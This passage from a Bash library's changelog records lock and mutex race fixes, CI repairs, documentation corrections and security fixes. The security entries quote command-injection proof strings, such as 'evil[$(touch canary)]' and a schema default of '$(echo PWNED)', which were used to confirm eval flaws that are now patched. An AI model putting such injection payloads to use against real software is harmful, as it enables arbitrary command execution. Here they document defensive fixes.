  `_ab_ansi_emit`, `ab::ansi::supports_color` and `ab::ansi::color_depth`
  read `${AB_ANSI_FORCE}` bare — one `unset` (a legitimate reset, and the
  pattern the 2.3.20 doc examples executor tripped over while verifying the
  rebuilt `ansi.md`) aborted the functions with an unbound-variable error
  pointing inside the module. All three reads now use `${AB_ANSI_FORCE:-0}`
  (reproducible crash confirmed before the fix; after it, `supports_color`
  answers rc=1, `color_depth` answers `0`, emitters stay silent and
  composers keep returning bytes, and re-exporting `AB_ANSI_FORCE=1`
  re-enables forced emission — all byte-checked with `od -c`).

### Tests
- **4 regression assertions added to `tests/modules/test_ansi.sh`** (unset-
  safety section, 24 total): every public flag-reading entry point survives a
  bare call after `unset` in a `set -u` child shell; `color_depth` answers
  `0` cleanly on the non-TTY pipe; no "unbound variable" text leaks to
  stderr; and the module state survives unset + re-set — `cursor_up 3`
  emits the real `ESC[3A` bytes again (od-checked).
- **`tests/modules/test_watch_dir.sh` — root fix for the 2.3.19 CI flake**
  ("dir: MODIFY event fired on content change — expected=true got=false",
  seen once on a loaded hosted runner). Root cause: the polling watcher
  emits on its first full cycle after the change (sleep 0.2 + find/stat
  pipeline); the old fixed 10×0.3 s window could expire before a correct
  watcher was ever polled again under runner parallelism. The CREATE/
  MODIFY/DELETE phases now wait bounded by observed state (deadline 12 s /
  12 s with delta re-arms / 6 s), end the moment the asserted line appears,
  and a dead watcher (no CREATE) fails its dependent phases fast so the
  file always stays inside the runner's 30 s timeout. Happy path unchanged
  (~8.3 s, 5 consecutive green runs).

### Documentation
- **`docs/api/modules/ansi.md`**: the "Do not `unset AB_ANSI_FORCE`" warning
  replaced by the new unset-safety contract (as of 2.3.21) with a verified
  copy-paste child-shell snippet (depth `0`, rc=1, real ESC bytes after
  re-set). `scripts/execute_doc_examples.sh` stays 6/6 EXEC-OK and
  `scripts/verify_ansi_assert_docs.sh` stays green (114 assertions).
- **Ghost lock-API purge across wiki/ and docs/ (26 sites in 16 files)**,
  each replacement verified against the actual `runtime/lock.sh` /
  `modules/mutex/mutex.sh` sources: `ab::lock::try_acquire` → the real
  `ab::lock::acquire NAME 0` single-attempt pattern (or `ab::lock::try`);
  `ab::lock::is_held` → `ab::lock::is_locked`; `ab::lock::force_release`
  (never existed) → the real auto-recovery contract (next acquire after
  holder death + ≥2 s grace) with the manual `rm -rf` fallback; the ghost
  `ab::lock::with NAME TIMEOUT -- CMD` signature → the real
  `ab::lock::with_timeout TIMEOUT NAME CMD` (no `--` separator exists);
  swapped `with_timeout NAME TIMEOUT` arg order fixed in three reference
  tables; ghost `--` in `ab::mutex::with` examples removed (the function
  takes `NAME [TIMEOUT_S] FUNC`, no separator); lock default timeout
  corrected from the invented "30s" to the real 10 s
  (`AB_LOCK_DEFAULT_TIMEOUT`). Files: wiki/{Testing,Performance,Advanced-
  Patterns,Troubleshooting,Debugging,Architecture-Overview,Migration,Home,
  Lock-Subsystem,Runtime-API-Reference,Module-API-Reference}.md,
  wiki/Cookbook-DevOps.md, docs/{architecture/overview,api/index,
  beginner/getting-started,examples/ci-cd}.md. A full-API census now shows
  every `ab::lock::*`/`ab::mutex::*` reference resolving to a real export.

---

## [2.3.20] — 2026-12-16

### Fixed
- **`ab::assert::suite_begin` printed its color constants as literal
  `\033[1m` text instead of real ESC bytes.** The suite header went
  through `printf '%b%s%b%s%b'` — the bold/reset constants (which hold
  literal `\033…` strings by design) were mapped to the two `%s`
  conversion slots, so every nested-suite header polluted output with
  visible escape text and printed no styling. The constants now go
  through `%b` (escape interpreter). Found by doc verification while
  rebuilding `docs/api/modules/assert.md`; captured byte-for-byte before
  and after with `od -c`. 8 regression assertions added to
  `tests/modules/test_assert.sh` (no literal backslash-033, real
  `ESC[1m`/`ESC[0m` bytes present, nested indentation matches depth,
  stack fully popped, `test` propagates rc without recording counters).

### Documentation
- **`docs/api/modules/ansi.md` rebuilt on the real API** (rebuild queue
  entry #1): all 30 exported functions documented with byte-exact
  sequences captured via `od -c` (cursor movement/visibility, erase,
  scroll, 7 attributes, named/256/truecolor colors with the full
  17-name table, `strip`, `supports_color`, `color_depth`), the
  TTY-awareness split (emitters vs composers) explained, and 2 complete
  runnable examples. The page had documented a fictional API of 15
  names (`color`, `style`, `wrap`, `esc`, `csi`, `raw`, `is_tty`,
  `cols`, `rows`, `size`, `cursor_to`, `clear_line`, `clear_screen`,
  `clear_to_end_of_line`, `clear_to_start_of_line`). Arabic parallel
  page `ansi.ar.md` added.
- **`docs/api/modules/assert.md` rebuilt on the real API** (rebuild
  queue entry #2): all 36 exported functions documented — the
  name-first counting model, 14 value assertions, `true`/`false`,
  7 file/command assertions, suites (with the real indentation
  contract), `test` rc-propagation semantics, skip/TODO markers,
  `report` rc = failure count, TAP v13 output shape, bail/verbose
  modes — plus 3 complete runnable examples (self-contained quick
  start, mock-app CLI test, strict CI mode). The page had documented
  12 ghost functions. Arabic parallel page `assert.ar.md` added.
  Arabic API pages now total 9.
- **Verification committed with the docs**: `scripts/verify_ansi_assert_docs.sh`
  (114 assertions — every byte sequence, rc and counter claim on the
  four pages) and `scripts/execute_doc_examples.sh` (extracts the
  complete-script examples from the pages and runs them, with
  signature gates so a layout change cannot produce a false pass).
  All 6 examples pass as published.
- **`docs/api/accuracy-audit.md` updated**: ansi/assert moved from the
  rebuild queue to the fixed table; queue is now 31 pages / 350 real
  ghost references (91 of the 441 scanner tokens are intentional
  warnings). Duplicate `schema.ar.md` nav entry removed from
  `mkdocs.yml`; the two new Arabic pages added to the nav.

---

## [2.3.19] — 2026-12-16

### Fixed
- **A recycled pid could impersonate a live holder and block stale
  recovery forever (CI-confirmed: 2.3.18's test_lock still lost an
  increment with a writer stuck for the full 10 s timeout).** Recovery
  used `kill -0 <pid>` as its only liveness proof; on loaded machines
  pids are recycled aggressively, so a RECYCLED-alive pid in the pid
  file made every contender treat the lock as held — mass timeouts and,
  in the task counter, degraded mints. Holders now record a
  **PID:STARTTIME fingerprint** (field 22 of /proc/<pid>/stat):
  recovery treats a pid as dead when the process is gone, is a zombie,
  or its starttime differs from the recorded one — i.e. the pid was
  recycled and the original holder is provably gone. Legacy pid-only
  records keep working through the old kill -0 path. Applied to all
  three mkdir-lock sites: `ab::lock`, the task counter, `ab::mutex`
  (recovery gate AND tomb re-verification).
- **`ab::task::wait` trusted the builtin `wait <pid>` for a job that
  run_async DISOWNS — the builtin's answer for a disowned pid is
  undefined, and pid recycling made it actively WRONG (observed on a
  1-CPU full-suite run: a `false` task reported status=done with
  exit_code 0 while the .rc file correctly said 1 — wait(1) had hit a
  recycled child of the test shell).** The .rc file written by the
  background job itself is the authoritative completion record; wait
  now polls it first (300 s deadline) and reports an honest rc=124
  timeout instead of silently claiming success when no record lands.
- **The task-counter degrade path could mint duplicate ids**
  (journal evidence: `DEGRADE ... holder=none tries=500` — a contender
  whose 500-try budget expired against a foreign dir minted unlocked,
  racing the real holder's counter write). The mint loop is
  restructured into a single path where the degrade re-checks the lock
  dir IMMEDIATELY before the counter write and keeps waiting if a real
  holder appeared — the race window shrinks from the whole 5 s budget
  to the microseconds between the check and the write.
- `ab::lock::owner`/`ab::mutex::owner` now return the bare PID per
  their documented contract (the pid file carries the fingerprint).
- Release-refused WARNs now state WHICH proof failed (`token=match|
  mismatch`) — CI logs made this diagnosis guesswork twice.

### Notes
- 2.3.18's release fixed the exit-trap rmdir race and the grace bypass
  (test_stress flipped to green on CI with it); the remaining test_lock
  red was this fingerprint blindspot, diagnosed by instrumented journal
  runs (`poll-mkdir-fail dir_exists=no`, `DEGRADE holder=none`,
  `status=done file=failed`).

## [2.3.18] — 2026-12-16

### Fixed
- **Concurrent writers lost increments under load: an exiting process's
  EXIT trap deleted the shared lock base directory out from under every
  concurrent poller (CI-confirmed: `test_stress`/`test_lock` failed on
  ubuntu-latest with `expected=5 got=4` + `release refused` warnings,
  while passing locally).** `ab::lock::cleanup` ended with
  `rmdir "${AB_LOCK_DIR}"` — between one holder's release and the next
  contender's mkdir the shared base dir is transiently EMPTY, so the
  first writer to exit removed it; every still-polling contender's
  `mkdir "${lock_dir}"` then failed ENOENT for the WHOLE timeout (its
  `mkdir -p` ran only once, at acquire entry). Instrumented journal
  proof: `poll-mkdir-fail ... dir_exists=no` repeated for the full
  timeout → mass `ERR_TIMEOUT` → writers killed by `set -e` before
  incrementing. The `rmdir` is removed: the base dir is a shared
  resource with no safe owner; `mkdir -p` on acquire re-creates it
  cheaply. A/B on one pinned CPU: a2311ee's lock.sh fails 5/5 rounds
  of the faithful 5-writer harness; 2.3.18 is clean 25/25.
- **Acquire now re-asserts the base dir on EVERY poll attempt**
  (`mkdir -p "${AB_LOCK_DIR}"` inside the loop): self-healing against
  ANY external removal of the shared parent, not just our own historical
  trap — a contender whose parent vanishes mid-poll acquires normally
  instead of timing out. (+2 regression tests: cleanup keeps the base
  dir; contender self-heals after `rm -rf AB_LOCK_DIR` mid-poll.)
- **The 2-second recovery grace was bypassable — it protected nothing
  in exactly the windows it exists for (journal-confirmed).** The grace
  compared the ts FILE's content (`ts_now - ts_own >= 2000`); when the
  ts file was unreadable, `ts_own=0` made the comparison ALWAYS true.
  During the owner's own `rm -rf` teardown the ts file unlinks before
  the dir does, so a dir being released could be claimed for recovery
  while its holder was mid-release (`recovery-dead-pid ... ts_own=0`
  in the journal). Second grain additionally truncated a 1.1 s old dir
  to an age of 2. The grace now uses the DIR's mtime at MILLISECOND
  grain (GNU `date -r` first, stat seconds ×1000 fallback); an
  unreadable mtime skips recovery that poll — conservative. (+2
  regression tests: fresh dir with dead pid survives a 1 s timeout;
  the aged dir is recovered, acquired and releasable after the grace.)

### Notes
- This release exists because 2.3.17's CI run exposed the two latent
  lock bugs above (both pre-date 2.3.17 — a2311ee reproduced them 5/5
  under the same harness; its single green CI run was luck). No API
  changes: the `lock` public surface, the token+pid release protocol
  and the tombstone claim protocol are byte-identical in behavior.

## [2.3.17] — 2026-12-16

### Fixed
- **`ab::lock::try` violated its documented non-blocking contract — it
  spun forever while the lock was held by a live process.** With
  `TIMEOUT_S=0` the acquire timeout check was gated on `timeout > 0`,
  so the zero-timeout path never timed out: a probe with a live holder
  had to be killed by an external 3 s timeout instead of returning 1
  in milliseconds. The guard is removed from the check (elapsed >=
  timeout·100): the first failed mkdir attempt on a `TIMEOUT_S=0`
  acquire now goes straight to the timeout branch (flock -n
  semantics). The only `TIMEOUT_S=0` caller is `try` itself, so
  positive-timeout behavior is byte-for-byte unchanged. (+4
  regression assertions in `tests/runtime/test_lock.sh`, bounded by a
  watchdog so a future regression fails the test instead of stalling
  the runner.)
- **`ab::mutex` carried the pre-2.3.15 lock.sh races and is now aligned
  with the token protocol (backlog: "مواءمة modules/mutex مع بروتوكول
  التوكن").** Its stale recovery was a bare `rm -rf` based on a stale
  dead-pid observation (the exact check-then-delete race fixed in
  lock.sh 2.3.15/2.3.16 — it could destroy a fresh foreign dir created
  in the check→act window and leave a live winner holding a phantom
  lock), and its release verified only the pid file. Ported verbatim:
  acquire/try_acquire mint a per-lock token, write `.token` before the
  pid file, and recover stale dirs only through **atomic-rename claim →
  re-verify inside the tomb → restore on live holder**; release requires
  token match AND pid match and refuses otherwise (`[mutex] WARN:
  release refused, ...`, rc=1). `try_acquire` attempts exactly one
  claim-based recovery instead of a bare rm -rf. (+10 regression
  assertions in `tests/modules/test_mutex.sh`: zero-timeout
  non-blocking, live holder never stolen, tampered token refused,
  dead-holder claim recovery, tombstone sweep.)
- **`ab::mutex::acquire`/`ab::mutex::wait` with `TIMEOUT_S=0` spun
  forever** (same `timeout > 0` gate as `ab::lock::try`). A zero
  timeout now performs a single check/attempt and returns 1 when
  held — consistent with the runtime lock semantics.
- **`ab::lock::with`/`with_timeout`/`try` could kill a `set -e` caller
  mid-wrapper and lose CMD's exit code** if the release inside the
  wrapper was refused (release gained a refusal rc=1 in 2.3.15; the
  wrappers still called it bare). The release result is now ignored
  (`|| true`): the wrappers always return CMD's exit code.
- **task-counter dead-holder steal backported to the 2.3.16 claim
  protocol.** `_ab_task_new_id`'s steal did `mv && rm -rf` without
  re-verifying the claimed dir inside the tomb, so a stale observation
  could destroy a fresh winner's lock dir created in the window (same
  class as the lock.sh 2.3.16 residual race); it also named tombstones
  with `$$` — sibling subshells share it — instead of
  `${BASHPID:-${$}}`. (+3 regression assertions in
  `tests/modules/test_task.sh`.)
- **Orphaned `.dead.*` tombstones accumulated forever in
  `AB_LOCK_DIR`/`AB_MUTEX_DIR`** when a process died between the
  rename-claim and the `rm -rf`. Both acquire paths now run a throttled,
  best-effort sweep (default TTL 1 h, one sweep per process per 60 s:
  `AB_LOCK_TOMBSTONE_TTL_S`/`AB_LOCK_SWEEP_INTERVAL_S`,
  `AB_MUTEX_TOMBSTONE_TTL_S`/`AB_MUTEX_SWEEP_INTERVAL_S`) that removes
  only tombstones older than the TTL — a claim mid-recovery is never
  pulled out from under its claimer. (backlog item closed)
- **`ab::mutex::list` reported `alive=yes` for every free mutex** — a
  recorded pid of `0` (the "free" sentinel) was fed to `kill -0`, which
  probes the whole process group and always succeeds. Liveness now
  requires a positive numeric pid.

### Documentation
- `docs/api/modules/lock.md` and `docs/api/modules/mutex.md` rebuilt on
  the real API with executed examples (verification script:
  36/36 assertions): lock.md documented a ghost `try_acquire`, ghost
  `MAX_TRIES` parameter, default `30`s, `is_held`, `force_release`,
  `is_stale`, and the pre-protocol "rm -rf" recovery — all replaced with
  the real `try`/`is_locked`/claim-protocol/tombstone-sweep reality;
  mutex.md documented a ghost `acquire_or_fail`, ghost
  `AB_MUTEX_POLL_MS`/`AB_MUTEX_STALE_TIMEOUT` variables, a wrong
  `AB_MUTEX_DIR` default, claimed mutex was a wrapper over lock (it is
  an independent implementation with the same protocol), and quoted the
  old garbled warning — replaced with the two-proof release contract.
- `wiki/Lock-Subsystem.md` and `docs/tutorials/04-concurrency.md`:
  same ghost APIs corrected (`try_acquire`→`try`, `is_held`→`is_locked`,
  `force_release` section replaced by the claim-protocol explanation,
  `ab lock` CLI commands that do not exist removed, real `list` output
  format, real lock-dir file layout).

## [2.3.16] — 2026-12-15

### Fixed
- **Concurrent stale-lock recovery could delete a fresh foreign lock
  (the residual race behind the 2.3.15 runner failure; runner-confirmed
  on 2.3.15's CI: `owner=..., us=...` release-refused warning + one
  lost counter update in `test_lock`).** Two contenders that both saw
  the same dead lock each did their own `rm -rf`: the first freed the
  path, a fresh acquirer immediately created a new lock there, and the
  second contender's removal — based on its earlier stale view —
  deleted the FRESH directory, leaving its new owner holding a lock
  that no longer existed (two writers inside the critical section).
  Stale recovery now claims the directory by **atomic rename to a
  private tombstone** (`mv` — a concurrent recovery either wins the
  rename or gets ENOENT, it can never rm a directory it did not
  claim), re-verifies the pid inside the claimed tomb (a live holder's
  dir that slipped through the microsecond claim window is restored to
  the original path so its release works), and only reaches recovery
  for dirs whose pid is provably dead AND whose acquisition stamp is
  at least 2 s old (grace period). The same rename-claim was applied
  to `ab::task`'s dead-holder steal. Verified: targeted recovery race
  (one dead dir + 8 concurrent contenders → 8/8 increments, zero
  leftovers), 6 load rounds (5/5 writers each), full suite 70/70.

---

## [2.3.15] — 2026-12-15

### Fixed
- **`ab::lock` release could delete a fresh foreign lock under
  contention (lock lost counter updates on a loaded CI runner;
  runner-confirmed).** The release verified the pid file and then
  `rm -rf`'d the PATH — between the two steps the lock could be
  released and re-created by another process, and the stale
  verification-then-delete removed the FRESH FOREIGN directory,
  leaving its new "owner" holding a lock that no longer existed: two
  writers inside the critical section, a lost increment, and the
  `[lock] WARN: release refused (owner=..., us=...)` warnings in the
  CI log. Release now requires TWO proofs, each closing one race:
  (1) **token match** — acquire mints a per-lock random token into
  `.token` (and keeps it in a per-process store); a fresh foreign
  directory carries a different token and can never be deleted by
  someone else's release; (2) **pid match** — closes cross-process
  release through subshell inheritance (a child inherits the parent's
  token store, so token match alone would let it release a lock
  minted by the parent). All acquire-side metadata writes are
  now `|| true` guarded so a metadata failure can never abort a
  `set -e` caller inside `ab::lock::acquire`.
  6 new regression assertions in `tests/runtime/test_lock.sh`
  (22 → 28): foreign release refused + lock survives, prefix-name
  isolation (`coll` vs `coll.sub`).
- **`ab::task` id counter degraded to unlocked minting while the
  holder was merely slow (duplicate ids on a loaded CI runner:
  10 parallel spawns → 9 unique).** The wait budget was 25 × 10 ms =
  250 ms; a runner legitimately exceeds that under contention and the
  loser proceeded WITHOUT the lock mid-increment. The holder now
  writes its pid inside the lock dir; a contender that finds the
  holder DEAD steals the directory instead of degrading, and the
  budget is 500 × 10 ms (5 s) — degradation now requires the holder
  to stay ALIVE for the whole window (pathological, not merely slow).
  4 new regression assertions in `tests/modules/test_task.sh`
  (40 → 44): live slow holder is waited for (≥0.1 s, elapsed measured
  with awk — no python3 dependency), increments exactly once, dead
  holder stolen immediately, lock dir removed after steal.

### CI
- **First CI run surfaced two environment-dependent failures; both
  fixed for real.** (1) `tests/integration/test_build_artifacts.sh`
  used `rg` (ripgrep), which GitHub runners do not ship — the count
  fell back to 0 and the file failed; replaced with `grep`/`grep -E`.
  (2) `tests/modules/test_watch_dir.sh` asserted the zombie-DEAD
  contract on a PID that busy runners can reap and recycle between the
  `kill -0` probe and the helper call; the zombie assertion is now
  gated on the state actually observable at call time (`Z` in
  `/proc/<pid>/stat`, read with a fork-free builtin `read` — a fork
  widens the window enough for the shell to reap the corpse), and the
  reaped-DEAD assertions only run when the PID is truly gone from
  `/proc`. Local stress: 5× `test_watch_dir` green. CI result for
  2.3.14: lint ✓ and determinism ✓ (the gate's first catch — see
  2.3.14); test job went green with these fixes in 2.3.15.

---

## [2.3.14] — 2026-12-15

### Fixed
- **`generated/manifests.cache` was machine-dependent (caught by the new
  CI determinism gate on its very first run).** The cache's last field
  (DIR) stored the module directory as an absolute path, so every clone
  outside the original build path produced different bytes —
  `ubuntu-latest` rebuilt it as `/home/runner/work/...` while the
  committed cache said `/home/z/my-project/...`, and the gate's
  `git diff --exit-code -- generated/` failed as designed. The cache
  now stores repo-relative dirs (the same convention index.sh adopted
  on 2026-12-11), and `ab::manifest::register_from_cache` resolves
  relative entries against `AB_ROOT_DIR` while absolute entries from
  pre-2.3.14 caches keep working. Regression assertions pin it:
  `manifests.cache: no absolute build-machine dirs` (must be 0) and
  `dirs are repo-relative` (≥40 entries) in
  `tests/integration/test_build_artifacts.sh`.

### CI
- **First CI run surfaced two environment-dependent failures; both fixed
  for real.** (1) `tests/integration/test_build_artifacts.sh` used
  `rg` (ripgrep), which GitHub runners do not ship — the count fell back
  to 0 and the file failed; replaced with `grep`/`grep -E`. (2)
  `tests/modules/test_watch_dir.sh` asserted the zombie-DEAD contract on
  a PID that busy runners can reap and recycle between the `kill -0`
  probe and the helper call; the zombie assertion is now gated on the
  state actually observable at call time (`Z` in `/proc/<pid>/stat`),
  and the reaped-DEAD assertions only run when the PID is truly gone
  from `/proc` — the contract stays asserted wherever a zombie is
  observable and never false-fails elsewhere. CI result for 2.3.14:
  lint ✓ and determinism ✓ (the determinism gate's first catch is
  exactly this cache fix); the test job surfaced a further set of
  concurrency-dependent failures (task counter duplicates, lock lost
  updates) fixed in 2.3.15.

---

## [2.3.13] — 2026-12-15

### Fixed
- **`ab::http::url_encode` relied on bash's ambiguous `$((` parse
  (SC1102, the only error-severity finding in the codebase).** The
  byte-wise encoding loop contained the token
  `$((printf '%%%02X' "'${byte}") 2>/dev/null)` — an ambiguous `$((`
  that only bash's fallback parse treats as a command substitution of a
  subshell; other shells (zsh parses `$((` differently) and future bash
  versions may read it as arithmetic and break URL encoding entirely.
  Rewritten to the explicit `$( )` form after verifying byte-identical
  output on ASCII, Arabic, control-byte, percent and emoji inputs with
  decode round-trips. 8 new regression assertions pin the byte-wise
  behavior (test_http 43 → 51): Arabic → `%D8%A3%D8%A8`, tab → `%09`,
  `100%` → `100%25`, emoji → `%F0%9F%9A%80`, plus full encode→decode
  round-trips including multi-byte sequences.
- **14 masked command-substitution return codes surfaced (SC2155,
  `local x="$(...)"`) across 5 shipped files.** `local` combined with an
  assignment on one line always exits 0, silently swallowing the inner
  command's failure — the same failure class the set -e hardening
  batches hunt, reachable through a lens those batches' scanner did not
  check. Sites: `file::backup` (bak path), `fmt::box` borders (×2),
  `ini::get`/`set`/`unset`/`has`/`list_keys` section+key normalization
  (×9), `log::audit` record, `log::rotate` backup name. Every inner
  command is deterministic today (proven: `_ab_ini_norm` is pure
  `printf '%s'`; `basename` on a `-f`-verified path; `date` with a
  fixed format and no input), so the split changes no reachable
  behavior — it makes any future regression loud instead of silently
  producing a wrong key, path or backup name. Covered by the existing
  ini/log/fmt/file suites.
- **`ab::arr::sort`/`sort_desc` false-positive silencing**: the eval-
  assigned `_len` probe tripped SC2154; silenced with an inline
  directive that records why the eval is safe (name gated by
  `_ab_arr_gate`), and intended word-splitting sites
  (`cp/grep ${flags}`, `set_deps/set_exports ${deps}`) documented with
  directives instead of silent quoting that would change behavior.

### CI
- **`.github/workflows/ci.yml` rebuilt — the previous file was inert
  theater.** (1) Push/PR branch filters were the literal string
  `ain, master]` (mangled, matched nothing); (2) the "Bash syntax
  check" ran `find -exec bash -n {{}} \;` — `{{}}` resolves to
  `{<filename>}`, every `bash -n` failed on a nonexistent file, and
  `find -exec` does not propagate exit statuses, so the step validated
  nothing while reporting success (verified empirically); (3) shellcheck
  ran with `|| true` so it could never fail, and CI never ran the test
  suite at all. The new pipeline has three real jobs: **lint**
  (shellcheck v0.10.0 pinned, `-S warning --exclude=SC2034,SC1090,SC1091`
  with zero findings enforced; whole-repo `bash -n` loop with real
  failure propagation), **test** (the full `tests/runner.sh`, 70 files),
  and **determinism** (a fresh `ab build` must byte-match the committed
  `generated/`, plus the hermetic two-build comparison). Gate policy and
  rationale documented in `docs/ci-cd/repo-gates.md` (bilingual).
- **Shellcheck adopted as a standing gate**: all 16 findings that
  survived the `-S warning` + by-design exclusions policy (1 error
  SC1102, 14 SC2155, 1 SC2154) were fixed this shift — the gate now runs
  at exactly 0 findings, and the three exclusions are documented design
  properties (SC2034 namespace-style API variables; SC1090/SC1091 the
  dynamic loader).

### Tests
- test_http 43 → 51 assertions (non-ASCII byte-wise encode + round-trip
  regressions), test_fmt 16 → 22 (first direct `ab::fmt::box` coverage:
  corners, title, content, exact 6-line structure).

---

## [2.3.12] — 2026-12-15

### Fixed
- **`ab::log` JSON format emitted invalid JSON for messages containing
  backslashes (medium, execution-confirmed).** The emitter printed every
  record through `printf '%b'`, which interprets backslash escapes. The
  JSON path escaped correctly at build time (`\` → `\\`, `"` → `\"` via
  `_ab_log_json_escape`), but `%b` un-escaped `\\` back to `\` on the way
  out: `ab::log::info 'path=C:\Users'` produced
  `{"msg":"path=\Users"}` — `\U` is not a valid JSON escape and every
  parser rejects the line. Only the colored-text branch needs `%b` (the
  color variables hold literal `\033[...]` sequences); the JSON,
  structured and plain-text branches now print with `printf '%s'` so
  caller data passes through verbatim. Verified end-to-end: emitted lines
  now round-trip through `json.loads` with the backslash, quote and
  literal `\n` cases intact. 4 new regression assertions (log 22 → 26).

### Documentation
- **`docs/api/modules/log.md` rebuilt on the real API** (top of the
  accuracy-audit queue): 18 real functions documented — `set_level`,
  `get_level`, `set_file`, `set_format`, `enable_color`/`disable_color`,
  `enable_timestamps`/`disable_timestamps`, `trace`, `debug`, `info`,
  `warn`, `error`, `fatal`, `structured`, `audit`, `rotate`, `flush`.
  All 8 ghost functions removed with an explicit accuracy note
  (`success`, `section`, `step`, `field`, `push_context`, `pop_context`,
  `is_debug`, `at_level`) and the three dead env vars
  (`AB_LOG_LEVEL`, `AB_LOG_FILE`, `AB_LOG_NO_COLOR` are read by nothing)
  replaced by the real contract: `ab::log::set_level` / `ab::log::set_file`
  / `AB_LOG_PREFIX`. Every example executed before publication
  (`scripts/verify_log_doc.sh`, 56 assertions, committed with the docs).
- **`docs/api/modules/log.ar.md` added** — full faithful Arabic parallel
  of the rebuilt page (8th Arabic API reference), same executed examples.
- **Man pages refreshed to the 2.3.12 reality**: `ab.1` (missing commands
  `upgrade`, `repl`, `watch-mode`, `deps`, `gen` added; `doctor` flags
  corrected — it accepts none; `changelog` default corrected 5 → 20; dead
  `AB_LOG_LEVEL` env var removed), `astrabash.7` (29+ → 46 modules, dead
  log env vars replaced by the real setters), `astrabash-modules.7`
  (per-module function lists verified against `declare -F`, ghost log
  entries removed, count corrected).

---

## [2.3.11] — 2026-12-15

### Security
- **Command execution through `ab::arr` array-name arguments (critical,
  canary-confirmed).** The arr module was the last unguarded consumer of
  caller-controlled eval strings: every public function interpolated the
  array NAME (and, in `contains`, the VALUE) into `eval`. The read path
  executed command substitutions — `ab::arr::first 'evil[$(touch canary)]'`
  created the canary file on bash 5.2. All 32 public entry points now gate
  array names to `^[A-Za-z_][A-Za-z0-9_]*$` (shared `_ab_arr_gate`: loud
  WARN on stderr + clean rc=1, same contract as the 2.3.6 queue::to_array
  and 2.3.10 schema/ui gates). `ab::arr::contains` was rewritten so the
  VALUE is never spliced into code at all — elements are extracted via a
  name-only eval and compared as plain data. 23 new regression assertions
  with canary files (arr 43 → 66).
- **`ab::ini::to_json` emitted invalid JSON for backslash, newline, tab and
  control-character values (high).** Only double quotes were escaped: a
  value like `C:\path` produced `\p` (which JSON decodes as an escape) and
  values with raw newlines broke every parser. New `_ab_ini_json_escape`
  doubles backslashes FIRST (order matters), then quotes, and walks
  control characters to `\n` / `\t` / `\r` / `\uXXXX` — output now
  round-trips through `ab::json::validate` and `ab::json::get`. Section
  names and keys are escaped too. 8 new assertions (ini 23 → 31).

### Fixed
- **Trailing `[[ ]] &&` on the function exit path returned 1 in 8 list/
  cleanup functions, killing bare callers under `set -e`** (mechanical
  sweep with `scan_trailing_and.py`: 250 sites, 18 on exit paths, 10 of
  them false positives — `|| true` suffixes and rc-as-boolean predicates
  like `validate::is_port` / `os::is_docker` were left untouched):
  - `ab::dotenv::list` — a stray last line without `=` returned 1
  - `ab::file::delete` — deleting a missing path returned 1 (rm -f is
    idempotent success by contract)
  - `ab::path::split` — a trailing or double slash (empty last part)
    returned 1
  - `ab::store::list_stores` — a dir removed between glob and check
  - `_ab_watch_dir_delta` — the last compared path unmodified
  - `ab::events::history` — an empty ring slot
  - `ab::registry::list_loaded` — a registered module with ts=0
  - `ab::cli::complete` — no completion candidate matched
  Each ends with an explicit `return 0` now. Regression tests reproduce
  the bare-call-under-set -e scenario in child shells (new suite
  tests/runtime/test_registry.sh — 70 test files total).
- **`ab::arr::slice` silently returned the WHOLE array for negative starts.**
  `[@]:-2` parses as the `:-` default operator; the offset now gets the
  required space after the colon (`[@]: -2`), negative starts work, and
  negative lengths — impossible on bash arrays ("substring expression < 0")
  — are rejected with a clean WARN + rc=1 instead of an abort.
- **`ab::arr::chunk` with size 0 looped forever** (`i += 0`); a
  non-integer size died with an arithmetic error under set -e. Both are now
  rejected with WARN + rc=1 (same contract as ui::progress_bar total<=0).

---

## [2.3.10] — 2026-12-14

### Security
- **Command execution through `ab::schema::field` names (critical).** Field
  names were stored raw and interpolated into the validator's `eval` read
  paths; a name like `evil[$(touch canary)]` executed the command substitution
  during `validate` (canary file created during this run's audit). Field names
  must now match `^[A-Za-z_][A-Za-z0-9_.-]*$` — dots and dashes stay legal
  (`db.host` keeps working, regression-tested), shell metacharacters are
  rejected with a `[schema] WARN` and rc=1. `validate` / `coerce` also gate the
  array-name argument with the strict-identifier contract already used by
  `ab::queue::to_array`.
- **Command execution through schema `default:` values (high).** The default
  assignment used `eval "${arr}[${fname}]=\"${val}\""`, so a default like
  `default:$(echo PWNED)` executed the substitution on every `validate` of a
  missing field (canary confirmed). All schema writes now go through
  `printf -v "${arr}[${key}]" '%s'` — verified to store subscripts on both
  associative and indexed arrays as pure data, never re-evaluated.

### Fixed
- **`ab::schema::validate_env` aborted the caller under `set -e` on dotted
  field names.** `${!fname}` fails with "invalid variable name" for `db.host`,
  and the default-value `export "${fname}=..."` failed the same way; both were
  unguarded. Non-identifier fields are now treated as unset (so `required`
  fires) and defaults are warn+skipped — same contract as `json::to_env` /
  `dotenv`.
- **Schema internals shadowed caller variables.** `validate` / `validate_env`
  / `coerce` declared locals named `ok`, `val`, `fname`; a caller array named
  `ok` made the internal `${ok[port]}` read hit the local scalar and die with
  "port: unbound variable" under `set -u` (reproduced). Internals are now
  `_ab_sch_`-prefixed.
- **`ab::schema::coerce` and `ab::schema::describe` silently dropped the last
  field of every schema** — `printf '%s'` (no trailing newline) + `while read`
  skips the final line, the same data-loss class as the 2.3.9 `arr` sort fix.
  Coercion now reaches every field (last-field regression test added) and
  `describe` lists them all.
- **`ab::ui::table` / `select` / `multiselect` / `list` aborted with a cryptic
  "bad substitution" on malformed array names**, killing callers under
  `set -e` (reproduced with `ab::ui::table h "r[" 2`). All four now gate the
  name argument with the `queue::to_array` contract: loud `[ui] WARN` + rc=1.
- **`ab::ui::progress_bar` produced garbage output for `total=0`** (two
  division-by-zero errors on stderr, an empty percent render, exit 0).
  `total` must now be a positive integer and `current` an integer; otherwise
  rc=1 with a clean warning — the same fail-loud contract as `arr::random`
  since 2.3.9. Valid inputs render unchanged (50%/100% tests still pass).
- **`ab::ini::to_env` aborted under `set -e` on INI keys that are not valid
  shell identifiers** (`my-key` → `export: 'P_MY-KEY=v1': not a valid
  identifier`, reproduced). Now warn+skip per key; valid keys still export
  (regression-tested end to end).
- **`ab::config::clear` returned rc=1 on sections with zero matches** — the
  trailing `[[ ]] && unset` made the loop's last iteration decide the
  function's exit code, killing bare callers under `set -e` (reproduced with
  `ab::config::clear nosuchsec`). Plain `if` now.
- **`ab::config::export` aborted under `set -e` on invalid identifier keys**
  (reproduced with `my-key`). Warn+skip, valid keys unaffected.
- **`ab::config::write_env` / `write_ini` aborted under `set -e` when the
